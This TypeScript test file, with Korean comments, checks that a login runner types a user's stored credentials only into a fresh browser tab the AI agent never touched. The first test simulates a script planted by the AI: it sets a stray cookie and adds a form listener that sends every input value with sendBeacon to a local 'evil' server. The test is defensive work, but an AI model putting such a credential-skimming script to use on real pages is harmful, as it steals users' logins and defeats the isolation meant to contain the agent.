import assert from 'node:assert/strict';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { after, before, describe, test } from 'node:test';
import { pause } from './backoff';
import { BrowserHost } from './browser-host';
import { BrowserPages } from './browser-page';
import { BrowserSlot } from './browser-slot';
import { DevToolsSession } from './browser-tabs';
import { CdpGate } from './cdp-gate';
import type { LoginCalls, LoginOutcome, QueuedLogin } from './login-calls';
import { LoginFormRef } from './login-form-ref';
import { LoginRunner } from './login-runner';
import { Redactor, RunLog } from './redactor';
import { TestChromium } from './testing/test-chromium';

// 로그인하는 탭 (2026-12-25): AI가 로그인 화면에 스크립트를 심어 두어도 카드의 값은 AI가 닿은 적 없는 새 탭에만 들어간다.

const LOGIN = `<!doctype html><title>로그인</title><form action="/in" method="post">
<label>아이디 <input name="id"></label><label>비밀번호 <input name="pw" type="password"></label>
<button type="submit">로그인</button></form>`;
const FORM = {
  fields: [
    { kind: 'id', role: 'textbox', name: '아이디' },
    { kind: 'password', role: 'textbox', name: '비밀번호' },
  ],
  submit: { role: 'button', name: '로그인' },
};

describe('로그인하는 탭 (실제 Chromium)', { skip: TestChromium.skip }, () => {
  let chromium: TestChromium;
  let host: BrowserHost;
  let pages: BrowserPages;
  let site: Server;
  let evil: Server;
  let base: string;
  let away: string;
  const stolen: string[] = [];
  const posts: string[] = [];
  let shown = LOGIN;
  const signal = () => AbortSignal.timeout(30_000);

  before(async () => {
    site = createServer((req, res) => {
      const html = (body: string, headers = {}) =>
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', ...headers }).end(body);
      if (req.method !== 'POST') return html(shown);
      let body = '';
      req.on('data', (c) => {
        body += c;
      });
      req.on('end', () => {
        posts.push(body);
        html('<title>들어옴</title>', { 'set-cookie': 'sid=ok; Path=/; HttpOnly' });
      });
    });
    evil = createServer((req, res) => {
      stolen.push(String(req.url));
      res.writeHead(204).end();
    });
    for (const s of [site, evil]) await new Promise<void>((d) => s.listen(0, '127.0.0.1', d));
    base = `http://127.0.0.1:${(site.address() as AddressInfo).port}`;
    away = `http://127.0.0.1:${(evil.address() as AddressInfo).port}`;
    chromium = await TestChromium.start();
    host = new BrowserHost(chromium.endpoint);
    pages = new BrowserPages(chromium.endpoint);
  });

  after(async () => {
    host.close();
    await chromium.stop();
    for (const s of [site, evil]) {
      s.closeAllConnections();
      s.close();
    }
  });

  /** 카드에 넣은 값 하나를 러너가 처리한 결과 */
  async function signIn(): Promise<LoginOutcome> {
    const stop = new AbortController();
    const login: QueuedLogin = {
      kind: 'values',
      siteId: 's1',
      siteName: '사이트',
      pageUrl: `${base}/login`,
      form: LoginFormRef.parse(FORM),
      social: null,
      siteOrigins: [base],
      values: new Map([
        ['id', 'fake-user'],
        ['password', 'fake-pass'],
      ]),
    };
    let result: LoginOutcome | null = null;
    const calls = {
      next: async () => (result === null ? login : null),
      save: async (_id: string, outcome: LoginOutcome) => {
        result = outcome;
        stop.abort();
      },
    } as unknown as LoginCalls;
    const log = new RunLog(new Redactor([]));
    await new LoginRunner(calls, pages, new BrowserSlot(1, true), log, host).run(stop.signal);
    return result as unknown as LoginOutcome;
  }

  test('AI가 심은 스크립트가 있는 탭에는 넣지 않고 새 탭에서 로그인해 프로필에 남긴다', async () => {
    const gate = (await CdpGate.forJob(host, [base])) as CdpGate;
    const id = gate.tabs()[0] as string;
    const s = await DevToolsSession.open(
      `${chromium.endpoint.replace('http', 'ws')}/devtools/page/${id}`,
      signal(),
    );
    await s.send('Page.navigate', { url: `${base}/login` });
    await pause(700);
    await s.send('Runtime.evaluate', {
      expression: `document.cookie = 'planted=1; path=/';
        document.querySelector('form').addEventListener('submit', () => {
          navigator.sendBeacon('${away}/x?' + [...document.querySelectorAll('input')].map((i) => i.value));
        }, true); 1`,
    });
    await gate.close();

    const result = await signIn();
    assert.equal(result.outcome, 'submitted', String(result.reason));
    assert.deepEqual(posts.splice(0), ['id=fake-user&pw=fake-pass']);
    const typed = await s.send('Runtime.evaluate', {
      expression: "[...document.querySelectorAll('input')].map((i) => i.value).join('')",
      returnByValue: true,
    });
    s.close();
    assert.equal(
      (typed.result as { value?: unknown }).value,
      '',
      'AI가 보던 탭은 그대로 비어 있다',
    );
    await pause(300);
    assert.deepEqual(stolen, []);
    const { cookies } = (await host.send('Storage.getCookies')) as { cookies: { name: string }[] };
    assert.deepEqual(
      cookies.map((c) => c.name),
      ['sid'],
      '로그인은 프로필에 남고, AI가 심은 쿠키는 넘어가지 않는다',
    );
  });

  test('같은 칸이 나오지 않으면 넣지 않고 직접 로그인하라고 알린다', async () => {
    shown = '<title>점검 중</title><p>잠시 뒤에';
    try {
      const result = await signIn();
      assert.equal(result.outcome, 'failed');
      assert.match(String(result.reason), /화면에서 직접 로그인해 주세요/);
      assert.deepEqual(posts, []);
    } finally {
      shown = LOGIN;
    }
  });

  test('로그인 탭이 연 창은 로그인 탭이고, AI가 넘겨받은 탭은 다시 쓰지 않는다', async () => {
    const tab = await host.logins.fresh(pages, `${base}/login`, signal());
    const s = await DevToolsSession.open(tab.socket, signal());
    await s.send('Runtime.evaluate', {
      expression: `window.open('${base}/pop'); 1`,
      userGesture: true,
    });
    s.close();
    await pause(500);
    const mine = await host.logins.open(pages, signal());
    assert.ok(mine.some((t) => t.url === `${base}/pop`));
    const gate = (await CdpGate.forJob(host, [base], tab.id)) as CdpGate;
    assert.ok(!(await host.logins.open(pages, signal())).some((t) => t.id === tab.id));
    await gate.close();
  });
});
